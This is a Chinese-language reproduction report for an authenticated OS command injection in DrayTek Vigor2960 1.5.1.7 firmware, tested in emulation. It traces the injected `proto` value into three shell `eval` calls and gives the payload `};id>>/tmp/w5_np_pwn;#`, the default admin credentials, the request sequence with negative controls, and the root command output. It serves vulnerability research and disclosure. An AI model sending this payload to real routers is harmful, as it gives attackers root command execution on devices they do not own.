# VULN-networkproto-eval —— DrayTek Vigor2960 1.5.1.7 `set_table` 选项值进入 `/lib/network/config.sh` 接口协议 `eval` 的 OS 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0`），本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_table` 处理（handler vaddr 0x26aa0，会话门 `cmp r0,#3`，即 level > 3）。`jsondata` 里 `options[].value` 经 0x15664 直接 `uci_set`（无字符过滤），同一请求随后走 hook 0x17758 → `/bin/config_apply network` → `/etc/init.d/network apply()` → `/sbin/ifup wan1` → `/lib/network/config.sh` 的 `setup_interface()`
- 触发机理：`setup_interface()` 把配置里的 `proto` 未加引号地送进三处 `eval` 上下文——行 368 `config_get mtu "$config" ${proto}_mtu`（`/etc/functions.sh` 138-143 的 `eval export -- "${1}=\${CONFIG_${2}_${3}:-\${4}}"`）、行 781 `eval "type setup_interface_$proto"`、行 783 `eval "setup_interface_$proto '$iface' '$config' '$proto' &"`。值 `};id>>/tmp/w5_np_pwn;#` 先闭合 `${...}` 展开，随后的 `;id>>/tmp/w5_np_pwn` 变成以 root 执行的命令；三处 eval 各执行一次，marker 因此是 3 行
- 可观察现象（对照 → 触发）：
  - 对照：`proto=w5mbenign` → HTTP 200（`status: -25`），apply 确实跑了但 `/tmp/w5_np_pwn` 不存在
  - 对照 2：同样的 payload 放进 `network.wan1.description`（不在 eval 用到的字段）→ HTTP 200，`/tmp/w5_np_pwn` 不存在
  - 上下文：同一 payload 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, ...}}`，无 marker
  - 触发：`proto=};id>>/tmp/w5_np_pwn;#` → HTTP 200，`/tmp/w5_np_pwn` 出现，72 字节 = 3 行 `uid=0(root) gid=0(root)`
- 证据（本目录）：
  - `evidence/VULN-networkproto-eval.pcap` —— 92 帧真实 dumpcap 抓包（sha256 `8680d384806f96fbe43e34ea42dfd6499d0a9e6ba5db294d9476eb734b7f984f`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-networkproto-eval.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`（耗时 38s，nonce `RV-d4d0c007d65546b8f7f82d84`）

## 2. 前置条件与边界

- 需要**管理员会话**（固件出厂默认口令，仅本地仿真环境使用）；无会话的同一请求返回 `status -10`
- 需要容器内 `/fw/tmp/web_apply_lock` 目录存在，且每次 network apply 前删除残留锁 `/fw/tmp/web_apply_lock/network`：该目录在真机由 `/etc/init.d/boot` 创建，仿真快照里没有；仿真缺 `/proc/uptime`，`network apply()` 在移除锁之前就中止（所以每次都要清锁）。这两项是**实验环境预置**（由 PoC 通过 `docker exec` 幂等准备），不是攻击面
- 响应里的 `status: -25` 来自仿真里缺 `/proc/uptime` 时 `/bin/config_apply` 的算术报错，属于实验环境噪声，与触发无关（对照与触发同码）
- 只用了 `proto` 字段；`description` 只作为阴性对照。未测 `network.wan1` 之外的表/其它接口协议消费点
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip` 内 `V2960_1517.all`；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`；本次验证实例为容器 `vigor2960-rv5`（宿主端口 18125→容器 80）
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-networkproto-eval.py" --target http://127.0.0.1:18096 \
     --cve VULN-networkproto-eval --project "$PROJ" \
     --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的容器是 `vigor2960-rv5`、宿主端口 18125（抓包 filter `tcp port 18125`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-networkproto-eval.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头；容器名可用 `--container` 或环境变量 `VIGOR_CONTAINER` 指定）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-networkproto-eval.pcap`，92 帧，14908 字节，sha256 `8680d384806f96fbe43e34ea42dfd6499d0a9e6ba5db294d9476eb734b7f984f`
- 本次运行 nonce：`RV-d4d0c007d65546b8f7f82d84`（见 `MANIFEST.json`；PCAP 原始字节里可检索到 6 次，证明抓包来自本次 PoC 运行）
- 登记时间（`MANIFEST.json` 的 `verified_at`，finalize 回填）：`2026-12-22T04:13:33Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18125`，started_at=`2026-12-22T03:58:27Z`，stopped_at=`2026-12-22T03:59:07Z`，tag=`rv-VULN-networkproto-eval-1797911907-2421862`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-d4d0c007d65546b8f7f82d84`
- 复核：`capinfos evidence/VULN-networkproto-eval.pcap`；`grep -a 'RV-d4d0c007d65546b8f7f82d84' evidence/VULN-networkproto-eval.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request' -T fields -e frame.number -e urlencoded-form.value`，共 6 个 POST / 6 个 200 响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 |
| 22 | `action=login`（`admin/admin` base64） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=set_table` jsondata modify network/wan1 proto=`w5mbenign`（对照） | 42 | 200，`status: -25` |
| 52 | 同上前提，options 含 `description=};id>>/tmp/w5_np_pwn;#`（对照 2） | 58 | 200，`status: -25` |
| 68 | `action=set_table` 同 payload，**无**会话 Cookie（上下文） | 72 | 200，`status: -10` |
| 82 | `action=set_table` proto=`};id>>/tmp/w5_np_pwn;#`，带会话（触发） | 88 | 200，`status: -25`，容器 `/tmp/w5_np_pwn` = 3 行 `uid=0(root) gid=0(root)` |

### 5.2 关键响应 / 日志

- 对照（`proto=w5mbenign`）：HTTP 200 `{"response": {"status": -25, ...}}`，容器内 `/tmp/w5_np_pwn` 不存在
- 对照 2（`description=};id>>/tmp/w5_np_pwn;#`）：HTTP 200，`uci get network.wan1.description` 回显原样存储，`/tmp/w5_np_pwn` 仍不存在
- 上下文（无 Cookie 同 payload）：HTTP 200 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`，无 marker
- 触发（`proto=};id>>/tmp/w5_np_pwn;#`，带管理员会话）：
  - `docker exec vigor2960-rv5 cat /fw/tmp/w5_np_pwn` → 72 字节：
    ```
    uid=0(root) gid=0(root)
    uid=0(root) gid=0(root)
    uid=0(root) gid=0(root)
    ```
    （三行对应 `setup_interface()` 行 368 / 781 / 783 三处 eval）
  - `chroot /fw /sbin/uci get network.wan1.proto` → `};id>>/tmp/w5_np_pwn;#`（原样存储，未做任何转义）
- PoC 每次请求都带 `X-Repro-Nonce: RV-d4d0c007d65546b8f7f82d84`，该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | HTTP 200 body `admin`，带 `SESSION_ID_VIGOR` |
| 对照 | `proto=w5mbenign` | apply 跑但无命令输出 | 200 `status -25`，无 `/tmp/w5_np_pwn` |
| 对照 2 | `description=};id>>/tmp/w5_np_pwn;#` | 字段被存但不在 eval 上 | 200，`uci get` 回显原样，无 marker |
| 上下文 | 触发 payload 无 Cookie | 认证拒绝，无命令输出 | 200，`status: -10`，无 marker |
| 触发 | `proto=};id>>/tmp/w5_np_pwn;#` | 三处 eval 各执行 `id`，marker 落盘 | 200，`/tmp/w5_np_pwn` 72 字节 3 行 `uid=0(root) gid=0(root)` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`）验证，未上真机；未验证 WAN 侧暴露
- 只动态验证了 `network.wan1.proto` 这一条字段链路；`network` 包其它接口/选项的同类消费点未逐一验证
- 注入只执行 `id` 重定向到 marker；未做持久化、提权后利用或配置更改以外的动作
- 仿真环境预置（非攻击面，见 §2）：`/fw/tmp/web_apply_lock` 目录、每次 apply 前清锁；`status -25` 属环境噪声
- 未测 `config_apply` 其它包（`ipsec_policy`、`ssltunnel` 等）的联动；相关 sink 见 `VULN-ipsecpolicy1339-eval` 与本项目其它报告
- 本报告引用的 hunt 阶段证据（无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt10/hunt/findings/VULN-networkproto-eval.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `set_table` handler 0x26aa0（会话门 0x26ae0）、options 分支 0x15664 → `uci_set` 0xa2c0、hook 0x17758；`/bin/config_apply`；`/etc/apply_mapping` 行 19；`/etc/init.d/network` 行 711-718/760/853-862；`/sbin/ifup` 行 123；`/lib/network/config.sh` 行 299/368/410/781/783；`/etc/functions.sh` 行 138-143
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- 同根因的其它 sink（本项目其它报告）：`VULN-ipsecpolicy1339-eval`（`/etc/init.d/ipsec_policy:1339 eval`）
